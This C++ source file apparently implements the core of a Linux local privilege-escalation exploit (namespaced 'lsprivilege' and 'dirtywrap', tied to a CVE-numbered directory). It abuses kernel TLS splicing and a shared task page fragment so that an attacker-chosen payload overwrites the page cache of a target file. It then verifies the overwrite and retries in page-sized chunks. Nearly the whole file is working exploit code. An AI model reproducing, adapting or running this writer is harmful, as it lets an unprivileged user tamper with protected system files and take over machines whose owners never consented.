#include "session/backend/cve_2026_145930/ktls_page_cache_writer.hpp"

#include "session/backend/cve_2026_145930/ktls_platform.hpp"

#include <algorithm>
#include <array>
#include <cerrno>
#include <cstring>
#include <limits>
#include <utility>

namespace lsprivilege::session::backend::dirtywrap {
    namespace {
        constexpr std::size_t kFillerLength = 16;
        /* The TLS 1.2 AES-GCM header, explicit IV, tag, and spliced filler
         * must share one page with the spliced target range; larger chunks
         * leave the page cache unmodified on Linux 6.12. */
        constexpr std::uint64_t kTlsHeaderLength = 5;
        constexpr std::uint64_t kTlsIvLength = 8;
        constexpr std::uint64_t kTlsTagLength = 16;
        constexpr std::uint64_t kRecordOverhead =
                kTlsHeaderLength + kTlsIvLength + kTlsTagLength +
                static_cast<std::uint64_t>(kFillerLength);
        constexpr std::size_t kVerifyBlockLength = 256;
        constexpr std::size_t kDrainBufferLength = 4096;
        constexpr std::array<std::byte, kFillerLength> kFillerBytes{};

        class OwnedFd final {
        public:
            OwnedFd() noexcept = default;

            ~OwnedFd() noexcept { reset(); }

            OwnedFd(const OwnedFd &) = delete;

            OwnedFd &operator=(const OwnedFd &) = delete;

            OwnedFd(OwnedFd &&other) noexcept : fd_(other.release()) {
            }

            OwnedFd &operator=(OwnedFd &&other) noexcept {
                if (this != &other) reset(other.release());
                return *this;
            }

            [[nodiscard]] bool valid() const noexcept { return fd_ >= 0; }

            [[nodiscard]] std::int32_t get() const noexcept { return fd_; }

            [[nodiscard]] std::int32_t release() noexcept {
                return std::exchange(fd_, -1);
            }

            void reset(std::int32_t fd = -1) noexcept {
                if (fd_ >= 0) platform::close_fd(fd_);
                fd_ = fd;
            }

        private:
            std::int32_t fd_ = -1;
        };

        [[nodiscard]] std::int32_t current_errno_or(
            std::int32_t fallback) noexcept {
            const std::int32_t value = errno;
            return value != 0 ? value : fallback;
        }

        [[nodiscard]] bool is_nonblocking_empty(std::int32_t error) noexcept {
            return error == EAGAIN || error == EWOULDBLOCK;
        }
    } // namespace

    KtlsPageCacheWriter::~KtlsPageCacheWriter() noexcept { destroy(); }

    void KtlsPageCacheWriter::close_owned(std::int32_t &fd) noexcept {
        if (fd >= 0) platform::close_fd(fd);
        fd = -1;
    }

    void KtlsPageCacheWriter::record_prepare_failure(
        WriterStep step, std::int32_t error_number) noexcept {
        last_step_ = step;
        last_error_ = error_number;
    }

    bool KtlsPageCacheWriter::open_tls_connection() noexcept {
        OwnedFd listener;
        listener.reset(platform::open_tcp_socket());
        if (!listener.valid()) {
            record_prepare_failure(WriterStep::TcpSocket,
                                   current_errno_or(EIO));
            return false;
        }

        std::uint16_t port = 0;
        if (platform::bind_listen_loopback(listener.get(), &port) != 0) {
            record_prepare_failure(WriterStep::BindListen,
                                   current_errno_or(EIO));
            return false;
        }

        OwnedFd client;
        client.reset(platform::open_tcp_socket());
        if (!client.valid()) {
            record_prepare_failure(WriterStep::TcpSocket,
                                   current_errno_or(EIO));
            return false;
        }
        if (platform::connect_loopback(client.get(), port) != 0) {
            record_prepare_failure(WriterStep::Connect,
                                   current_errno_or(EIO));
            return false;
        }

        OwnedFd peer;
        peer.reset(platform::accept_client(listener.get()));
        if (!peer.valid()) {
            record_prepare_failure(WriterStep::Accept,
                                   current_errno_or(EIO));
            return false;
        }
        listener.reset();

        if (platform::enable_tls_tx(client.get()) != 0) {
            record_prepare_failure(WriterStep::TlsEnable,
                                   current_errno_or(EIO));
            return false;
        }

        tls_fd_ = client.release();
        peer_fd_ = peer.release();
        return true;
    }

    bool KtlsPageCacheWriter::open_filler_pair() noexcept {
        std::int32_t fds[2] = {-1, -1};
        if (platform::open_unix_stream_pair(fds) != 0) {
            record_prepare_failure(WriterStep::SocketPair,
                                   current_errno_or(EIO));
            return false;
        }
        filler_read_fd_ = fds[0];
        filler_write_fd_ = fds[1];
        return true;
    }

    std::int32_t KtlsPageCacheWriter::prepare() noexcept {
        if (prepared_) return 0;
        destroy();
        last_step_ = WriterStep::None;
        last_error_ = 0;

        const std::int64_t queried_page_size = platform::query_page_size();
        if (queried_page_size <= 0) {
            record_prepare_failure(
                WriterStep::PageSize,
                current_errno_or(EINVAL));
            return -1;
        }
        const std::uint64_t page_size =
                static_cast<std::uint64_t>(queried_page_size);
        if ((page_size & (page_size - 1)) != 0) {
            record_prepare_failure(WriterStep::PageSize, EINVAL);
            return -1;
        }
        page_size_ = page_size;

        if (!open_tls_connection()) {
            destroy();
            return -1;
        }
        if (!open_filler_pair()) {
            destroy();
            return -1;
        }
        prepared_ = true;
        return 0;
    }

    void KtlsPageCacheWriter::destroy() noexcept {
        close_owned(filler_write_fd_);
        close_owned(filler_read_fd_);
        close_owned(peer_fd_);
        close_owned(tls_fd_);
        page_size_ = 0;
        prepared_ = false;
    }

    bool KtlsPageCacheWriter::reset_transport(
        bool reset_tls, bool reset_filler) noexcept {
        bool ok = true;
        if (reset_tls) {
            close_owned(peer_fd_);
            close_owned(tls_fd_);
            ok = open_tls_connection();
        }
        if (ok && reset_filler) {
            close_owned(filler_write_fd_);
            close_owned(filler_read_fd_);
            ok = open_filler_pair();
        }
        if (!ok) {
            destroy();
            if (last_step_ == WriterStep::None) {
                last_step_ = WriterStep::TransportReset;
                last_error_ = EIO;
            }
        }
        return ok;
    }

    KtlsPageCacheWriter::AttemptResult KtlsPageCacheWriter::run_attempt(
        const PageAccess &access, std::int32_t target_fd,
        std::uint64_t offset, std::span<const std::byte> payload) noexcept {
        /* Each protocol operation is a single exact-length call: DirtyWrap
         * record/slot geometry depends on exact operation boundaries, so a short
         * result fails the attempt instead of being completed by looping. */
        const std::size_t length = payload.size();
        const std::int64_t requested = static_cast<std::int64_t>(length);
        std::int32_t pipe_fds[2] = {-1, -1};
        if (platform::create_pipe(pipe_fds) != 0) {
            return {WriteOutcome::CleanFailure, WriterStep::Pipe,
                    current_errno_or(EIO), false, false};
        }
        OwnedFd pipe_read;
        pipe_read.reset(pipe_fds[0]);
        OwnedFd pipe_write;
        pipe_write.reset(pipe_fds[1]);

        const std::int64_t target_to_pipe = page_access::stage_exact(
            access, target_fd, offset, pipe_write.get(), length);
        if (target_to_pipe != requested) {
            return {WriteOutcome::CleanFailure, WriterStep::TargetToPipe,
                    target_to_pipe < 0 ? current_errno_or(EIO) : EIO, false,
                    false};
        }

        /* The kTLS TX scratch allocation and the AF_UNIX filler splice share
         * current->task_frag. The record only overwrites the target page
         * cache when that frag starts at compound-page offset zero, so roll
         * over any cached page (possibly still pinned by an in-flight record)
         * before the first TLS splice. */
        if (platform::reset_task_page_frag(page_size_) != 0) {
            return {WriteOutcome::CleanFailure, WriterStep::FragExhaust,
                    current_errno_or(EIO), false, false};
        }

        const std::int64_t target_to_tls = platform::splice_bytes(
            pipe_read.get(), nullptr, tls_fd_, nullptr, length, true);
        if (target_to_tls != requested) {
            return {WriteOutcome::CleanFailure, WriterStep::TargetToTls,
                    target_to_tls < 0 ? current_errno_or(EIO) : EIO,
                    target_to_tls > 0, false};
        }

        const std::int64_t filler_sent = platform::send_bytes(
            filler_write_fd_, kFillerBytes.data(), kFillerBytes.size(), false);
        if (filler_sent !=
            static_cast<std::int64_t>(kFillerBytes.size())) {
            return {WriteOutcome::CleanFailure, WriterStep::FillerSend,
                    filler_sent < 0 ? current_errno_or(EIO) : EIO, true,
                    filler_sent > 0};
        }

        const std::int64_t filler_to_pipe = platform::splice_bytes(
            filler_read_fd_, nullptr, pipe_write.get(), nullptr, kFillerLength,
            false);
        if (filler_to_pipe !=
            static_cast<std::int64_t>(kFillerLength)) {
            return {WriteOutcome::CleanFailure, WriterStep::FillerToPipe,
                    filler_to_pipe < 0 ? current_errno_or(EIO) : EIO, true,
                    true};
        }

        const std::int64_t filler_to_tls = platform::splice_bytes(
            pipe_read.get(), nullptr, tls_fd_, nullptr, kFillerLength, true);
        if (filler_to_tls !=
            static_cast<std::int64_t>(kFillerLength)) {
            return {WriteOutcome::CleanFailure, WriterStep::FillerToTls,
                    filler_to_tls < 0 ? current_errno_or(EIO) : EIO, true,
                    false};
        }

        const std::int64_t payload_sent = platform::send_bytes(
            tls_fd_, payload.data(), length, true);
        if (payload_sent != requested) {
            return {WriteOutcome::Indeterminate, WriterStep::PayloadSend,
                    payload_sent < 0 ? current_errno_or(EIO) : EIO, true,
                    false};
        }

        const std::byte final_byte{};
        const std::int64_t flushed = platform::send_bytes(
            tls_fd_, &final_byte, 1, false);
        if (flushed != 1) {
            return {WriteOutcome::Indeterminate, WriterStep::FlushSend,
                    flushed < 0 ? current_errno_or(EIO) : EIO, true, false};
        }

        std::array<std::byte, kDrainBufferLength> drain_buffer{};
        for (;;) {
            const std::int64_t received = platform::recv_nonblocking(
                peer_fd_, drain_buffer.data(), drain_buffer.size());
            if (received > 0) continue;
            if (received == 0) break;
            if (errno == EINTR) continue;
            if (is_nonblocking_empty(errno)) break;
            return {WriteOutcome::Indeterminate, WriterStep::DrainReceive,
                    current_errno_or(EIO), true, false};
        }

        std::array<std::byte, kVerifyBlockLength> verify_buffer{};
        std::size_t verified = 0;
        while (verified < length) {
            const std::size_t want =
                    std::min(kVerifyBlockLength, length - verified);
            std::size_t got = 0;
            while (got < want) {
                const std::uint64_t position =
                        offset + static_cast<std::uint64_t>(verified) +
                        static_cast<std::uint64_t>(got);
                const std::int64_t read = page_access::read_at(
                    access, target_fd, verify_buffer.data() + got,
                    want - got, position);
                if (read < 0) {
                    if (errno == EINTR) continue;
                    return {WriteOutcome::Indeterminate,
                            WriterStep::VerifyRead, current_errno_or(EIO),
                            true, false};
                }
                if (read == 0) {
                    return {WriteOutcome::Indeterminate,
                            WriterStep::VerifyRead, EIO, true, false};
                }
                got += static_cast<std::size_t>(read);
            }
            if (std::memcmp(verify_buffer.data(),
                            payload.data() + verified, want) != 0) {
                return {WriteOutcome::Indeterminate,
                        WriterStep::VerifyMismatch, 0, true, false};
            }
            verified += want;
        }

        return {WriteOutcome::Completed, WriterStep::None, 0, true, false};
    }

    WriteResult KtlsPageCacheWriter::write(
        const WriteRequest &request,
        std::uint32_t attempt_budget) noexcept {
        if (!prepared_) {
            return {WriteOutcome::CleanFailure, 0, 0,
                    WriterStep::NotPrepared, 0};
        }
        if (!request.access.valid()) {
            return {WriteOutcome::CleanFailure, 0, 0,
                    WriterStep::InvalidRequest, EINVAL};
        }
        if (request.access.is_direct() && request.target_fd < 0) {
            return {WriteOutcome::CleanFailure, 0, 0,
                    WriterStep::InvalidRequest, EBADF};
        }
        if (request.payload.empty()) {
            return {WriteOutcome::CleanFailure, 0, 0,
                    WriterStep::InvalidRequest, EINVAL};
        }
        const std::uint64_t total =
                static_cast<std::uint64_t>(request.payload.size());
        constexpr std::uint64_t kMaxOffset =
                static_cast<std::uint64_t>(
                    std::numeric_limits<std::int64_t>::max());
        if (request.file_offset > kMaxOffset ||
            total > kMaxOffset - request.file_offset) {
            return {WriteOutcome::CleanFailure, 0, 0,
                    WriterStep::InvalidRequest, EOVERFLOW};
        }

        const std::uint64_t max_chunk =
                page_size_ > kRecordOverhead ? page_size_ - kRecordOverhead
                                             : 1;
        const auto chunk_capacity = [this, max_chunk](
                std::uint64_t position) noexcept {
            const std::uint64_t page_remaining =
                    page_size_ - (position % page_size_);
            return std::min(page_remaining, max_chunk);
        };
        std::uint64_t chunk_count = 0;
        const std::uint64_t end = request.file_offset + total;
        for (std::uint64_t position = request.file_offset; position < end;) {
            if (chunk_count >=
                static_cast<std::uint64_t>(attempt_budget)) {
                return {WriteOutcome::CleanFailure, 0, 0,
                        WriterStep::AttemptBudgetExhausted, 0};
            }
            ++chunk_count;
            position += chunk_capacity(position);
        }

        std::size_t processed = 0;
        std::uint32_t attempts = 0;
        while (processed < request.payload.size()) {
            const std::uint64_t offset =
                    request.file_offset +
                    static_cast<std::uint64_t>(processed);
            const std::uint64_t remaining =
                    static_cast<std::uint64_t>(
                        request.payload.size() - processed);
            const std::size_t chunk_length = static_cast<std::size_t>(
                std::min(chunk_capacity(offset), remaining));
            const std::span<const std::byte> chunk =
                    request.payload.subspan(processed, chunk_length);

            if (attempts >= attempt_budget) {
                return {WriteOutcome::CleanFailure,
                        static_cast<std::uint64_t>(processed), attempts,
                        WriterStep::AttemptBudgetExhausted, 0};
            }

            for (;;) {
                ++attempts;
                const AttemptResult attempt = run_attempt(
                    request.access, request.target_fd, offset, chunk);
                if (attempt.outcome == WriteOutcome::Completed) {
                    processed += chunk_length;
                    break;
                }
                if (attempt.outcome == WriteOutcome::Indeterminate) {
                    return {WriteOutcome::Indeterminate,
                            static_cast<std::uint64_t>(processed), attempts,
                            attempt.step, attempt.error_number};
                }
                if (attempts >= attempt_budget) {
                    return {WriteOutcome::CleanFailure,
                            static_cast<std::uint64_t>(processed), attempts,
                            attempt.step, attempt.error_number};
                }
                if (attempt.tls_record_dirty || attempt.filler_residue) {
                    if (!reset_transport(attempt.tls_record_dirty,
                                         attempt.filler_residue)) {
                        return {WriteOutcome::CleanFailure,
                                static_cast<std::uint64_t>(processed),
                                attempts, last_step_, last_error_};
                    }
                }
            }
        }

        return {WriteOutcome::Completed,
                static_cast<std::uint64_t>(processed), attempts,
                WriterStep::None, 0};
    }
} // namespace lsprivilege::session::backend::dirtywrap
